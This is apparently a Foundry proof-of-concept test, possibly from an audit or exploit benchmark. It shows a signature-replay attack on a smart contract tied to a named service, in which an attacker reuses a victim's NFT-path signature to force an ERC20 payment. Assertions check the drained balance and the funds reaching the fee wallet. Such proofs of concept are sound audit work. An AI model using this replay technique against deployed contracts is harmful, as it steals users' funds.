// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_225_L13b1_r2 is ExhibitHarness {
    uint256 private constant COST = 100e18;
    string private constant PROPOSAL = "base64Proposal";
    string private constant SERVER = "app.crestal.network";
    address private constant FEE_WALLET = 0x7D8be0Dd8915E3511fFDDABDD631812be824f578;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);
        _impact("amount_victim_paid", COST);

        _configurePayment();

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBEEF);
        _fundAndApprove(victim);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _protocol(FEE_WALLET);

        bytes memory sig = _sign(pk);

        // Attacker replays the victim's NFT-path signature into the token path
        // with an attacker-chosen tokenAddress, forcing the victim to pay ERC20.
        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            projectId, PROPOSAL, address(0), SERVER, address(mockToken), sig
        );

        // Harm 1: victim's ERC20 balance was drained by the attacker-chosen payment path.
        assertEq(
            mockToken.balanceOf(victim),
            1000e18 - COST,
            "victim did not pay via reused NFT-path signature"
        );
        // Harm 2: an agent/deployment request was created on the victim's behalf.
        assertTrue(requestID != bytes32(0), "no deployment request created");
        assertEq(
            blueprint.getLatestDeploymentRequestID(victim),
            requestID,
            "deployment request not attributed to victim"
        );
        // Harm 3: the fee wallet received the victim's funds.
        assertEq(mockToken.balanceOf(FEE_WALLET), COST, "fee wallet did not receive victim funds");
    }

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundAndApprove(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign(uint256 pk) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}

